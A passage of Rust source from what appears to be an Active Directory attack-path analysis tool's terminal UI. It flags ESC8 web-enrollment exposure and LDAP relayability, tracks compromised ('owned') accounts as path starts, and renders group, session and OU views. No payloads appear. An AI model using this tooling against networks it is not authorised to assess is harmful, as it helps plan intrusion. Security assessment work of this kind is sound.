        .any(|edge| edge.kind == EdgeKind::ESC8)
        || blood_bool_prop(
            graph,
            id,
            &[
                "esc8",
                "hasvulnerablewebenrollmentendpoint",
                "vulnerablewebenrollment",
                "webenrollment",
                "adcswebenrollment",
                "httpenabled",
                "webenrollmentenabled",
            ],
        )
}

fn ui_dc_is_relayable_to_ldap(graph: &Graph, id: NodeId) -> bool {
    ui_bool_prop(
        graph,
        id,
        &["ldapsigningrequired", "ldapserverintegrityrequired"],
    ) == Some(false)
        || ui_i64_prop(graph, id, &["ldapserverintegrity", "ldapsigning"])
            .is_some_and(|value| value < 2)
        || ui_bool_prop(
            graph,
            id,
            &["ldapchannelbindingrequired", "channelbindingrequired"],
        ) == Some(false)
        || ui_i64_prop(
            graph,
            id,
            &["ldapchannelbinding", "ldapchannelbindingenforcement"],
        )
        .is_some_and(|value| value < 2)
}

fn ui_bool_prop(graph: &Graph, id: NodeId, aliases: &[&str]) -> Option<bool> {
    let (_, value) = ui_find_node_prop(graph, id, aliases)?;
    graph.property_as_bool(value)
}

fn ui_i64_prop(graph: &Graph, id: NodeId, aliases: &[&str]) -> Option<i64> {
    let (_, value) = ui_find_node_prop(graph, id, aliases)?;
    ui_property_i64(graph, value)
}

fn ui_edge_bool_prop(graph: &Graph, id: EdgeId, aliases: &[&str]) -> Option<bool> {
    let props = graph.edge_props.get(id as usize)?;
    props.iter().find_map(|(key, value)| {
        ui_prop_key_matches(graph.str(*key), aliases)
            .then(|| graph.property_as_bool(value))
            .flatten()
    })
}

fn ui_property_i64(graph: &Graph, value: &PropertyValue) -> Option<i64> {
    match value {
        PropertyValue::Bool(value) => Some(i64::from(*value)),
        PropertyValue::I64(value) => Some(*value),
        PropertyValue::U64(value) => (*value).try_into().ok(),
        PropertyValue::F64(value) => Some(*value as i64),
        PropertyValue::String(id) => {
            let raw = graph.str(*id).trim();
            raw.parse::<i64>().ok().or_else(|| {
                raw.strip_prefix("0x")
                    .or_else(|| raw.strip_prefix("0X"))
                    .and_then(|value| i64::from_str_radix(value, 16).ok())
            })
        }
    }
}

fn ui_edge_raw_kind(graph: &Graph, id: EdgeId) -> Option<String> {
    let value = graph.edge_property(id, "raw_kind").or_else(|| {
        graph
            .edge_props
            .get(id as usize)
            .into_iter()
            .flatten()
            .find_map(|(key, value)| {
                (normalize_prop_key(graph.str(*key)) == "rawkind").then_some(value)
            })
    })?;
    Some(normalize_prop_key(&graph.property_as_string(value)).to_ascii_uppercase())
}

fn ui_default_path_starts(graph: &Graph) -> Vec<NodeId> {
    graph
        .nodes
        .iter()
        .filter(|node| matches!(node.kind, NodeKind::User | NodeKind::Computer))
        .map(|node| node.id)
        .collect()
}

fn ui_owned_path_starts(graph: &Graph, state: &UiState) -> Vec<NodeId> {
    let mut starts = BTreeSet::new();
    starts.extend(graph.bitmap("owned"));
    starts.extend(
        state
            .owned_nodes
            .iter()
            .copied()
            .filter(|id| graph.node(*id).is_some()),
    );
    starts.into_iter().collect()
}

fn ui_node_is_owned(graph: &Graph, state: &UiState, id: NodeId) -> bool {
    state.owned_nodes.contains(&id) || graph.bitmap("owned").contains(id)
}

fn ui_is_membership_edge(kind: EdgeKind) -> bool {
    matches!(kind, EdgeKind::MemberOf | EdgeKind::AzureMemberOf)
}

fn ui_show_user_member_of(graph: &Graph, state: &mut UiState, id: NodeId) -> Result<()> {
    let node = graph.node(id).context("node not found")?;
    if node.kind != NodeKind::User {
        bail!("Member Of is available only for User objects");
    }
    let mut ids = graph
        .outgoing_edges(id)
        .filter(|edge| ui_is_membership_edge(edge.kind))
        .map(|edge| edge.dst)
        .collect::<Vec<_>>();
    ui_sort_node_ids(graph, &mut ids);
    ids.dedup();
    ui_set_center_nodes_without_select(
        graph,
        state,
        format!("Member Of {}", graph.node_name(id)),
        &ids,
    )?;
    state.message = format!("loaded memberships for {}", graph.node_name(id));
    Ok(())
}

fn ui_show_group_members(graph: &Graph, state: &mut UiState, id: NodeId) -> Result<()> {
    let node = graph.node(id).context("node not found")?;
    if node.kind != NodeKind::Group {
        bail!("Members is available only for Group objects");
    }
    let mut ids = graph
        .incoming_edges(id)
        .filter(|edge| ui_is_membership_edge(edge.kind))
        .map(|edge| edge.src)
        .collect::<Vec<_>>();
    ui_sort_node_ids(graph, &mut ids);
    ids.dedup();
    ui_set_center_nodes_without_select(
        graph,
        state,
        format!("Members of {}", graph.node_name(id)),
        &ids,
    )?;
    state.message = format!("loaded members for {}", graph.node_name(id));
    Ok(())
}

fn ui_show_user_sessions(graph: &Graph, state: &mut UiState, id: NodeId) -> Result<()> {
    let node = graph.node(id).context("node not found")?;
    if node.kind != NodeKind::User {
        bail!("Sessions is available only for User objects");
    }
    let mut ids = BTreeSet::new();
    for edge in graph.incoming_edges(id) {
        if edge.kind == EdgeKind::HasSession {
            ids.insert(edge.src);
        }
    }
    for edge in graph.outgoing_edges(id) {
        if edge.kind == EdgeKind::HasSession {
            ids.insert(edge.dst);
        }
    }
    let mut ids = ids.into_iter().collect::<Vec<_>>();
    ui_sort_node_ids(graph, &mut ids);
    ui_set_center_nodes_without_select(
        graph,
        state,
        format!("Sessions for {}", graph.node_name(id)),
        &ids,
    )?;
    state.message = format!("loaded sessions for {}", graph.node_name(id));
    Ok(())
}

fn ui_foreign_membership_edges(graph: &Graph, src_kind: NodeKind) -> Vec<EdgeId> {
    graph
        .edges
        .iter()
        .filter(|edge| edge.kind == EdgeKind::MemberOf)
        .filter(|edge| {
            graph
                .node(edge.src)
                .is_some_and(|node| node.kind == src_kind)
        })
        .filter(|edge| {
            graph
                .node(edge.dst)
                .is_some_and(|node| node.kind == NodeKind::Group)
        })
        .filter(|edge| {
            let src_domain = ui_node_domain(graph, edge.src);
            let dst_domain = ui_node_domain(graph, edge.dst);
            src_domain.is_some() && dst_domain.is_some() && src_domain != dst_domain
        })
        .map(|edge| edge.id)
        .collect()
}

fn ui_node_domain(graph: &Graph, id: NodeId) -> Option<String> {
    let name = graph.node_name(id);
    if let Some((_, domain)) = name.rsplit_once('@') {
        let domain = domain.trim();
        if !domain.is_empty() {
            return Some(domain.to_ascii_uppercase());
        }
    }
    let dn = graph
        .node(id)
        .and_then(|node| node.distinguished_name)
        .map(|dn| graph.str(dn))?;
    ui_domain_from_dn(dn)
}

fn ui_domain_from_dn(dn: &str) -> Option<String> {
    let parts = dn
        .split(',')
        .filter_map(|part| {
            let part = part.trim();
            if part.to_ascii_uppercase().starts_with("DC=") {
                Some(part[3..].trim().to_owned())
            } else {
                None
            }
        })
        .collect::<Vec<_>>();
    (!parts.is_empty()).then(|| parts.join(".").to_ascii_uppercase())
}

fn ui_map_ou_structure(graph: &Graph, state: &mut UiState) {
    if !state.ou_initialized {
        state.expanded_ous = ui_initial_expanded_directories(graph);
        state.ou_initialized = true;
    }
    let (lines, rows, clicks, stats) = ui_directory_tree_lines(graph, state, &state.expanded_ous);
    state.ou_rows = rows;
    state.set_center("Map OU structure", lines, stats);
    state.center_clicks = clicks;
    state
        .center_spans
        .insert(0, ui_directory_filter_line(graph, state).spans);
}

fn ui_directory_filter_line(graph: &Graph, state: &UiState) -> UiSpanLine {
    let mut line = UiSpanLine {
        text: String::new(),
        spans: Vec::new(),
    };
    for (index, filter) in UiDirectoryObjectFilter::ALL.into_iter().enumerate() {
        if index > 0 {
            line.text.push_str("  ");
        }
        let x1 = ui_char_count(&line.text) + 1;
        let marker = if state.directory_object_filter_enabled(filter) {
            "[V]"
        } else {
            "[ ]"
        };
        line.text.push_str(&format!("{marker} {}", filter.label()));
        let x2 = ui_char_count(&line.text);
        line.spans.push(UiTextSpan {
            x1,
            x2,
            label: filter.label().to_owned(),
            action: UiClickAction::ToggleDirectoryObjectFilter(filter),
            color: Some(UI_COLOR_DEFAULT),
        });
    }
    line.text.push_str("  ");
    let x1 = ui_char_count(&line.text) + 1;
    let all_expanded = ui_all_directory_branches_expanded(graph, state);
    let (marker, label) = if all_expanded {
        ("[V]", "Fold all")
    } else {
        ("[ ]", "Unfold all")
    };
    line.text.push_str(&format!("{marker} {label}"));
    let x2 = ui_char_count(&line.text);
    line.spans.push(UiTextSpan {
        x1,
        x2,
        label: label.to_owned(),
        action: UiClickAction::ToggleAllDirectoryBranches,
        color: Some(UI_COLOR_DEFAULT),
    });
    line
}

fn ui_all_directory_branches_expanded(graph: &Graph, state: &UiState) -> bool {
    let directories = ui_directory_dns(graph);
    !directories.is_empty() && directories.iter().all(|dn| state.expanded_ous.contains(dn))
}

fn ui_directory_object_is_visible(state: &UiState, kind: NodeKind) -> bool {
    UiDirectoryObjectFilter::ALL
        .into_iter()
        .find(|filter| filter.matches_node(kind))
        .is_some_and(|filter| state.directory_object_filter_enabled(filter))
}

fn ui_toggle_ou(graph: &Graph, state: &mut UiState, value: &str) -> Result<()> {
    let value = value.trim();
    let dn = if let Ok(index) = value.parse::<usize>() {
        state
            .ou_rows
            .get(index.saturating_sub(1))
            .map(|row| row.dn.clone())
            .with_context(|| format!("OU row not found: {index}; run ou first"))?
    } else {
        let normalized = ui_normalize_dn(value);
        state
            .ou_rows
            .iter()
            .find(|row| {
                row.dn == normalized
                    || ui_directory_label(&row.dn, &row.dn).eq_ignore_ascii_case(value)
            })
            .map(|row| row.dn.clone())
            .with_context(|| format!("directory container not found: {value}; run ou first"))?
    };
    if !state.expanded_ous.remove(&dn) {
        state.expanded_ous.insert(dn);
    }
    let previous_offset = state.center_offset;
    ui_map_ou_structure(graph, state);
    state.center_offset = previous_offset.min(state.center_lines.len().saturating_sub(1));
    Ok(())
}

fn ui_initial_expanded_directories(graph: &Graph) -> BTreeSet<String> {
    ui_directory_dns(graph)
        .into_iter()
        .filter(|dn| ui_directory_depth(dn) <= 2)
        .collect()
}

fn ui_directory_tree_lines(
    graph: &Graph,
    state: &UiState,
    expanded_ous: &BTreeSet<String>,
) -> (
    Vec<String>,
    Vec<UiOuRow>,
    BTreeMap<usize, UiClickAction>,
    UiStats,
) {
    let directory_dns = ui_directory_dns(graph);
    if directory_dns.is_empty() {
        return (
            vec![
                ui_directory_filter_line(graph, state).text,
                "No directory objects found".to_owned(),
            ],
            Vec::new(),
            BTreeMap::new(),
            UiStats {
                rows: 2,
                ..UiStats::default()
            },
        );
    }

    let directory_ids = graph
        .nodes
        .iter()
        .filter(|node| {
            matches!(
                node.kind,
                NodeKind::Domain | NodeKind::OU | NodeKind::Container
            )
        })
        .filter_map(|node| {
            node.distinguished_name
                .map(|dn| (ui_normalize_dn(graph.str(dn)), node.id))
        })
        .filter(|(dn, _)| directory_dns.contains(dn))
        .collect::<BTreeMap<_, _>>();
    let mut child_directories = BTreeMap::<String, Vec<String>>::new();
    let mut roots = Vec::new();
    for dn in &directory_dns {
        if let Some(parent) = ui_nearest_directory_parent(dn, &directory_dns) {
            child_directories
                .entry(parent)
                .or_default()
                .push(dn.clone());
        } else {
            roots.push(dn.clone());
        }
    }

    let mut object_children = BTreeMap::<String, Vec<NodeId>>::new();
    for node in &graph.nodes {
        if !matches!(
            node.kind,
            NodeKind::User | NodeKind::Group | NodeKind::Computer
        ) {
            continue;
        }
        if !ui_directory_object_is_visible(state, node.kind) {
            continue;
        }
        let Some(dn) = node.distinguished_name.map(|dn| graph.str(dn)) else {
            continue;
        };
        let Some(parent) = ui_parent_dn(dn).map(|dn| ui_normalize_dn(&dn)) else {
            continue;
        };
        if directory_dns.contains(&parent) {
            object_children.entry(parent).or_default().push(node.id);
        }
    }

    roots.sort();
    for values in child_directories.values_mut() {
        values.sort();
    }
    for values in object_children.values_mut() {
        ui_sort_node_ids(graph, values);
    }

    let mut lines = vec![
        ui_directory_filter_line(graph, state).text,
        "Shows custom OUs plus Users, Computers, and Domain Controllers. Click a row to open or close it."
            .to_owned(),
    ];
    let mut rows = Vec::new();
    let mut clicks = BTreeMap::new();
    let mut stats = UiStats::default();
    {
        let mut context = UiDirectoryRenderContext {
            graph,
            state,
            expanded_ous,
            directory_ids: &directory_ids,
            child_directories: &child_directories,
            object_children: &object_children,
            lines: &mut lines,
            rows: &mut rows,
            clicks: &mut clicks,
            stats: &mut stats,
        };
        for root in &roots {
            ui_render_directory_node(&mut context, root, 0);
        }
    }
    stats.rows = lines.len();
    (lines, rows, clicks, stats)
}

struct UiDirectoryRenderContext<'a> {
    graph: &'a Graph,
    state: &'a UiState,
    expanded_ous: &'a BTreeSet<String>,
    directory_ids: &'a BTreeMap<String, NodeId>,
    child_directories: &'a BTreeMap<String, Vec<String>>,
    object_children: &'a BTreeMap<String, Vec<NodeId>>,
    lines: &'a mut Vec<String>,
    rows: &'a mut Vec<UiOuRow>,
    clicks: &'a mut BTreeMap<usize, UiClickAction>,
    stats: &'a mut UiStats,
}

fn ui_render_directory_node(context: &mut UiDirectoryRenderContext<'_>, dn: &str, depth: usize) {
    let normalized = ui_normalize_dn(dn);
    let expanded = context.expanded_ous.contains(&normalized);
    let line_index = context.lines.len();
    context.rows.push(UiOuRow {
        dn: normalized.clone(),
    });
    context
        .clicks
        .insert(line_index, UiClickAction::ToggleOu(normalized.clone()));
    if let Some(id) = context.directory_ids.get(&normalized) {
        context.stats.add_node(context.graph, *id);
    }
    let marker = if expanded { "-" } else { "+" };
    context.lines.push(format!(
        "{}[{}] {}",
        "  ".repeat(depth),
        marker,
        ui_directory_label(
            dn,
            context
                .directory_ids
                .get(&normalized)
                .map(|id| context.graph.node_name(*id))
                .unwrap_or(dn),
        )
    ));
    if !expanded {
        return;
    }

    let children = context
        .child_directories
        .get(&normalized)
        .cloned()
        .unwrap_or_default();
    for child in children {
        ui_render_directory_node(context, &child, depth + 1);
    }

    let objects = context
        .object_children
        .get(&normalized)
        .cloned()
        .unwrap_or_default();
    for object in objects {
        if let Some(node) = context.graph.node(object) {
            context.stats.add_node(context.graph, object);
            let line_index = context.lines.len();
            context.lines.push(format!(
                "{}  - [{}] {}",
                "  ".repeat(depth),
                node.kind,
                ui_node_name_with_owned_marker(context.graph, context.state, object)
            ));
            context
                .clicks
                .insert(line_index, UiClickAction::SelectNode(object));
        }
    }
}

fn ui_parent_dn(dn: &str) -> Option<String> {
    dn.split_once(',')
        .map(|(_, parent)| parent.trim().to_owned())
}

fn ui_normalize_dn(dn: &str) -> String {
    dn.trim().to_ascii_lowercase()
}

fn ui_directory_dns(graph: &Graph) -> BTreeSet<String> {
    let mut directories = BTreeSet::new();
    for node in &graph.nodes {
        if !matches!(
            node.kind,
            NodeKind::Domain
                | NodeKind::OU
                | NodeKind::Container
                | NodeKind::User
                | NodeKind::Group
                | NodeKind::Computer
        ) {
            continue;
        }
        let Some(dn) = node.distinguished_name.map(|dn| graph.str(dn)) else {
            continue;
        };
        if matches!(
            node.kind,
            NodeKind::Domain | NodeKind::OU | NodeKind::Container
        ) && ui_is_allowed_directory_dn(dn)
        {
            directories.insert(ui_normalize_dn(dn));
        }
        if dn.trim_start().to_ascii_uppercase().starts_with("DC=") {
            continue;
        }
        let mut parent = ui_parent_dn(dn);
        while let Some(current) = parent {
            let is_domain = current.trim_start().to_ascii_uppercase().starts_with("DC=");
            if ui_is_allowed_directory_dn(&current) {
                directories.insert(ui_normalize_dn(&current));
            }
            if is_domain {
                break;
            }
            parent = ui_parent_dn(&current);
        }
    }
    directories
}

fn ui_is_allowed_directory_dn(dn: &str) -> bool {
    let first = dn.split(',').next().unwrap_or(dn).trim();
    let Some((kind, value)) = first.split_once('=') else {
        return false;
    };
    if kind.eq_ignore_ascii_case("DC") || kind.eq_ignore_ascii_case("OU") {
        return true;
    }
    kind.eq_ignore_ascii_case("CN")
        && matches!(
            value.trim().to_ascii_uppercase().as_str(),
            "USERS" | "COMPUTERS" | "DOMAIN CONTROLLERS"
        )
}

fn ui_nearest_directory_parent(dn: &str, directory_dns: &BTreeSet<String>) -> Option<String> {
    let mut parent = ui_parent_dn(dn);
    while let Some(current) = parent {
        let normalized = ui_normalize_dn(&current);
        if directory_dns.contains(&normalized) {
            return Some(normalized);
        }
        parent = ui_parent_dn(&current);
    }
    None
}

fn ui_directory_depth(dn: &str) -> usize {
    dn.split(',')
        .filter(|part| !part.trim().to_ascii_uppercase().starts_with("DC="))
        .count()
}

fn ui_directory_label(dn: &str, fallback: &str) -> String {
    let first = dn.split(',').next().unwrap_or(dn).trim();
    let Some((kind, value)) = first.split_once('=') else {
        return fallback.to_owned();
    };
    if kind.eq_ignore_ascii_case("DC") {
        return ui_domain_from_dn(dn).unwrap_or_else(|| fallback.to_owned());
    }
    if kind.eq_ignore_ascii_case("OU") || kind.eq_ignore_ascii_case("CN") {
        return value.trim().to_ascii_uppercase();
    }
    fallback.to_owned()
}

fn ui_sort_node_ids(graph: &Graph, ids: &mut [NodeId]) {
    ids.sort_by(|left, right| {
        graph
            .node_name(*left)
            .to_ascii_lowercase()
            .cmp(&graph.node_name(*right).to_ascii_lowercase())
    });
}

fn ui_set_center_nodes(
    graph: &Graph,
    state: &mut UiState,
    title: impl Into<String>,
    ids: &[NodeId],
) -> Result<()> {
    if ids.is_empty() {
        state.set_center(
            title,
            vec!["No entries found".to_owned()],
            UiStats::default(),
        );
    } else {
        state.selected = ids.first().copied();
        let rows = ui_node_lines(graph, state, ids);
        state.set_center(
            title,
            rows.iter().map(|row| row.text.clone()).collect(),
            ui_stats_for_nodes(graph, ids),
        );
        state.center_spans = rows
            .into_iter()
            .enumerate()
            .map(|(idx, row)| (idx, row.spans))
            .collect();
    }
    Ok(())
}

fn ui_set_center_nodes_without_select(
    graph: &Graph,
    state: &mut UiState,
    title: impl Into<String>,
    ids: &[NodeId],
) -> Result<()> {
    if ids.is_empty() {
        state.set_center(
            title,
            vec!["No entries found".to_owned()],
            UiStats::default(),
        );
    } else {
        let rows = ui_node_lines(graph, state, ids);
        state.set_center(
            title,
            rows.iter().map(|row| row.text.clone()).collect(),
            ui_stats_for_nodes(graph, ids),
        );
        state.center_spans = rows
            .into_iter()
            .enumerate()
            .map(|(idx, row)| (idx, row.spans))
            .collect();
    }
    Ok(())
}

fn ui_node_lines(graph: &Graph, state: &UiState, ids: &[NodeId]) -> Vec<UiSpanLine> {
    ids.iter()
        .map(|id| {
            let mut row = UiSpanLine {
                text: String::new(),
                spans: Vec::new(),
            };
            ui_append_node_ref(graph, state, *id, &mut row);
            row
        })
        .collect()
}

fn ui_set_center_edges(
    graph: &Graph,
    state: &mut UiState,
    title: impl Into<String>,
    ids: &[EdgeId],
) -> Result<()> {
    if ids.is_empty() {
        state.set_center(
            title,
            vec!["No entries found".to_owned()],
            UiStats::default(),
        );
    } else {
        if state.selected.is_none() {
            state.selected = ids
                .first()
                .and_then(|id| graph.edge(*id))
                .map(|edge| edge.src);
        }
        let (rows, clicks) = ui_edge_lines_with_expansion(graph, state, ids);
        let stats = ui_stats_for_edges(graph, ids);
        state.set_center(
            title,
            rows.iter().map(|row| row.text.clone()).collect(),
            stats.clone(),
        );
        state.center_stats = stats;
        state.center_clicks = clicks;
        state.center_spans = rows
            .into_iter()
            .enumerate()
            .map(|(idx, row)| (idx, row.spans))
            .collect();
    }
    Ok(())
}

#[cfg(test)]
fn ui_edge_lines(graph: &Graph, state: &UiState, ids: &[EdgeId]) -> Vec<UiSpanLine> {
    ui_edge_lines_with_expansion(graph, state, ids).0
}

fn ui_edge_lines_with_expansion(
    graph: &Graph,
    state: &UiState,
    ids: &[EdgeId],
) -> (Vec<UiSpanLine>, BTreeMap<usize, UiClickAction>) {
    let mut rows = Vec::new();
    let mut clicks = BTreeMap::new();
    compressed_edge_rows(graph, ids)
        .into_iter()
        .for_each(|row| match row {
            CompressedEdgeRow::Edge(id) => {
                if let Some(line) = ui_edge_line(graph, state, id) {
                    rows.push(line);
                }
            }
            CompressedEdgeRow::Summary { hidden } => {
                let hidden_rows = hidden
                    .iter()
                    .filter_map(|id| ui_edge_line(graph, state, *id))
                    .collect::<Vec<_>>();
                let row_idx = rows.len();
                clicks.insert(
                    row_idx,
                    UiClickAction::ExpandHiddenRows {
                        row: row_idx,
                        rows: hidden_rows,
                    },
                );
                rows.push(UiSpanLine {
                    text: hidden_relationships_line(hidden.len()),
                    spans: Vec::new(),
                });
            }
        });
    (rows, clicks)
}

fn ui_edge_line(graph: &Graph, state: &UiState, id: EdgeId) -> Option<UiSpanLine> {
    let edge = graph.edge(id)?;
    let mut row = UiSpanLine {
        text: String::new(),
        spans: Vec::new(),
    };
    ui_append_node_ref(graph, state, edge.src, &mut row);
    row.text.push_str(" --> ");
    ui_append_edge_kind_ref(graph, edge.id, &mut row);
    row.text.push_str(" --> ");
    ui_append_edge_target_ref(graph, state, edge, &mut row);
    Some(row)
}

fn compressed_edge_rows(graph: &Graph, ids: &[EdgeId]) -> Vec<CompressedEdgeRow> {
    let mut groups = BTreeMap::<(NodeId, String), Vec<EdgeId>>::new();
    for id in ids {
        let Some(edge) = graph.edge(*id) else {
            continue;
        };
        groups
            .entry((edge.src, ui_edge_display_kind(graph, edge.id)))
            .or_default()
            .push(*id);
    }

    let mut emitted = BTreeSet::<(NodeId, String)>::new();
    let mut rows = Vec::new();
    for id in ids {
        let Some(edge) = graph.edge(*id) else {
            continue;
        };
        let key = (edge.src, ui_edge_display_kind(graph, edge.id));
        let Some(group) = groups.get(&key) else {
            continue;
        };
        if group.len() < RELATIONSHIP_COMPRESSION_TRIGGER {
            rows.push(CompressedEdgeRow::Edge(*id));
            continue;
        }
        if !emitted.insert(key) {
            continue;
        }
        let mut visible = group.clone();
        visible.sort_by(|left, right| relationship_edge_target_cmp(graph, *left, *right));
        rows.extend(
            visible
                .iter()
                .copied()
                .take(RELATIONSHIP_COMPRESSION_VISIBLE_LIMIT)
                .map(CompressedEdgeRow::Edge),
        );
        rows.push(CompressedEdgeRow::Summary {
            hidden: visible
                .into_iter()
                .skip(RELATIONSHIP_COMPRESSION_VISIBLE_LIMIT)
                .collect(),
        });
    }
    rows
}

fn relationship_edge_target_cmp(graph: &Graph, left: EdgeId, right: EdgeId) -> std::cmp::Ordering {
    let left_dst = graph.edge(left).map(|edge| edge.dst);
    let right_dst = graph.edge(right).map(|edge| edge.dst);
    match (left_dst, right_dst) {
        (Some(left_dst), Some(right_dst)) => {
            relationship_target_cmp(graph, left_dst, right_dst).then_with(|| left.cmp(&right))
        }
        _ => left.cmp(&right),
    }
}

fn ui_append_edge_kind_ref(graph: &Graph, id: EdgeId, row: &mut UiSpanLine) {
    let text = ui_edge_display_kind(graph, id);
    let action = if ui_relationship_has_help(&text) {
        UiClickAction::SelectEdge(id)
    } else {
        UiClickAction::DisplayOnly
    };
    let x1 = ui_char_count(&row.text) + 1;
    row.text.push_str(&text);
    let x2 = ui_char_count(&row.text);
    row.spans.push(UiTextSpan {
        x1,
        x2,
        label: text,
        action,
        color: Some(UI_COLOR_RELATION),
    });
}

fn ui_append_edge_target_ref(
    graph: &Graph,
    state: &UiState,
    edge: &abh_schema::EdgeRecord,
    row: &mut UiSpanLine,
) {
    let trust_name = matches!(
        edge.kind,
        EdgeKind::SameForestTrust | EdgeKind::CrossForestTrust | EdgeKind::TrustedBy
    )
    .then(|| ui_edge_string_prop(graph, edge.id, &["TargetDomainName", "target_domain_name"]))
    .flatten();
    let Some(name) = trust_name.filter(|name| !name.trim().is_empty()) else {
        ui_append_node_ref(graph, state, edge.dst, row);
        return;
    };
    let kind = graph
        .node(edge.dst)
        .map(|node| node.kind.as_str())
        .unwrap_or("Domain");
    let label = format!("[{kind}] {name}");
    let x1 = ui_char_count(&row.text) + 1;
    ui_append_node_kind_paint_spans(row, kind, &label);
    row.text.push(' ');
    ui_append_paint_span(
        row,
        &name,
        &label,
        UiClickAction::DisplayOnly,
        UI_COLOR_OBJECT,
    );
    let x2 = ui_char_count(&row.text);
    row.spans.push(UiTextSpan {
        x1,
        x2,
        label,
        action: UiClickAction::SelectNode(edge.dst),
        color: None,
    });
}

fn ui_edge_string_prop(graph: &Graph, id: EdgeId, aliases: &[&str]) -> Option<String> {
    let props = graph.edge_props.get(id as usize)?;
    props.iter().find_map(|(key, value)| {
        ui_prop_key_matches(graph.str(*key), aliases).then(|| graph.property_as_string(value))
    })
}

fn ui_edge_display_kind(graph: &Graph, id: EdgeId) -> String {
    let Some(edge) = graph.edge(id) else {
        return "Unknown".to_owned();
    };
    if edge.kind != EdgeKind::Unknown {
        return edge.kind.as_str().to_owned();
    }
    graph
        .edge_property(id, "raw_kind")
        .map(|value| graph.property_as_string(value))
        .unwrap_or_else(|| edge.kind.as_str().to_owned())
}

fn ui_relationship_has_help(relationship: &str) -> bool {
    relationship.eq_ignore_ascii_case("WriteDacl")
        || GENERATED_HELP_RELATIONSHIPS
            .iter()
            .any(|candidate| candidate.eq_ignore_ascii_case(relationship))
}

fn ui_node_ref(graph: &Graph, state: &UiState, id: NodeId) -> String {
    graph
        .node(id)
        .map(|node| {
            format!(
                "[{}] {}",
                node.kind,
                ui_node_name_with_owned_marker(graph, state, id)
            )
        })
        .unwrap_or_else(|| ui_node_name_with_owned_marker(graph, state, id))
}

fn ui_node_name_with_owned_marker(graph: &Graph, state: &UiState, id: NodeId) -> String {
    let marker = if ui_node_is_owned(graph, state, id) {
        " [!!]"
    } else {
        ""
    };
    format!("{}{}", node_display_name(graph, id), marker)
}

fn node_display_name(graph: &Graph, id: NodeId) -> String {
    let name = graph.node_name(id);
    if !is_sid(name) {
        return name.to_owned();
    }
    let sid = graph
        .node(id)
        .and_then(|node| node.sid.or(node.object_id))
        .map(|sid| graph.str(sid))
        .unwrap_or(name);
    let Some(domain_sid) = sid_domain_prefix(sid) else {
        return name.to_owned();
    };
    let Some(domain) = domain_name_for_sid(graph, domain_sid) else {
        return name.to_owned();
    };
    format!("({domain}) {name}")
}

fn sid_domain_prefix(sid: &str) -> Option<&str> {
    let sid = sid.trim();
    if !sid.to_ascii_uppercase().starts_with("S-1-5-21-") {
        return None;
    }
    let (domain_sid, _) = sid.rsplit_once('-')?;
    (domain_sid.matches('-').count() >= 6).then_some(domain_sid)
}

fn domain_name_for_sid<'a>(graph: &'a Graph, domain_sid: &str) -> Option<&'a str> {
    graph
        .nodes
        .iter()
        .filter(|node| node.kind == NodeKind::Domain)
        .find(|node| {
            node.sid
                .or(node.object_id)
                .map(|sid| graph.str(sid).eq_ignore_ascii_case(domain_sid))
                .unwrap_or(false)
                || blood_string_prop(graph, node.id, &["domainsid", "domain_sid"])
                    .is_some_and(|sid| sid.eq_ignore_ascii_case(domain_sid))
        })
        .map(|node| graph.node_name(node.id))
        .filter(|name| !is_sid(name))
}

fn ui_append_node_ref(graph: &Graph, state: &UiState, id: NodeId, row: &mut UiSpanLine) {
    let x1 = ui_char_count(&row.text) + 1;
    let label = ui_node_ref(graph, state, id);
    if let Some(node) = graph.node(id) {
        let name = node_display_name(graph, id);
        ui_append_node_kind_paint_spans(row, node.kind.as_str(), &label);
        row.text.push(' ');
        ui_append_paint_span(
            row,
            &name,
            &label,
            UiClickAction::DisplayOnly,
            UI_COLOR_OBJECT,
        );
        if ui_node_is_owned(graph, state, id) {
            row.text.push_str(" [!!]");
        }
    } else {
        ui_append_paint_span(
            row,
            &label,
            &label,
            UiClickAction::DisplayOnly,
            UI_COLOR_OBJECT,
        );
    }
    let x2 = ui_char_count(&row.text);
    row.spans.push(UiTextSpan {
        x1,
        x2,
        label,
        action: UiClickAction::SelectNode(id),
        color: None,
    });
}

fn ui_append_node_kind_paint_spans(row: &mut UiSpanLine, kind: &str, label: &str) {
    ui_append_paint_span(row, "[", label, UiClickAction::DisplayOnly, UI_COLOR_MUTED);
    ui_append_paint_span(
        row,
        kind,
        label,
        UiClickAction::DisplayOnly,
        UI_COLOR_SECTION,
    );
    ui_append_paint_span(row, "]", label, UiClickAction::DisplayOnly, UI_COLOR_MUTED);
}

fn ui_append_paint_span(
    row: &mut UiSpanLine,
    text: &str,
    label: &str,
    action: UiClickAction,
    color: u8,
) {
    let x1 = ui_char_count(&row.text) + 1;
    row.text.push_str(text);
    let x2 = ui_char_count(&row.text);
    row.spans.push(UiTextSpan {
        x1,
        x2,
        label: label.to_owned(),
        action,
        color: Some(color),
    });
}

fn ui_set_center_paths(
    graph: &Graph,
    state: &mut UiState,
    title: impl Into<String>,
    paths: &[abh_algorithms::PathResult],
) -> Result<()> {
    if paths.is_empty() {
        state.set_center(title, vec!["No paths found".to_owned()], UiStats::default());
    } else {
        state.selected = paths.first().and_then(|path| path.nodes.first()).copied();
        let (lines, clicks) = ui_path_lines(graph, state, paths);
        state.set_center(
            title,
            lines.iter().map(|row| row.text.clone()).collect(),
            ui_stats_for_paths(graph, paths),
        );
        state.center_clicks = clicks;
        state.center_spans = lines
            .into_iter()
            .enumerate()
            .map(|(idx, row)| (idx, row.spans))
            .collect();
    }
    Ok(())
}

fn ui_set_center_rows(
    state: &mut UiState,
    title: impl Into<String>,
    rows: &[Vec<(String, String)>],
) {
    if rows.is_empty() {
        state.set_center(title, vec!["No rows found".to_owned()], UiStats::default());
        return;
    }
    let headers = rows[0]
        .iter()
        .map(|(key, _)| key.clone())
        .collect::<Vec<_>>();
    let mut lines = Vec::with_capacity(rows.len() + 1);
    lines.push(headers.join(" | "));
    for row in rows {
        lines.push(
            row.iter()
                .map(|(_, value)| value.as_str())
                .collect::<Vec<_>>()
                .join(" | "),
        );
    }
    state.set_center(
        title,
        lines,
        UiStats {
            rows: rows.len(),
            ..UiStats::default()
        },
    );
}

fn ui_path_lines(
    graph: &Graph,
    state: &UiState,
    paths: &[abh_algorithms::PathResult],
) -> (Vec<UiSpanLine>, BTreeMap<usize, UiClickAction>) {
    let mut lines = Vec::new();
    let mut clicks = BTreeMap::new();
    for path in paths {
        let line_index = lines.len();
        let mut row = UiSpanLine {
            text: String::new(),
            spans: Vec::new(),
        };
        for (pos, node_id) in path.nodes.iter().copied().enumerate() {
            if !row.text.is_empty() {
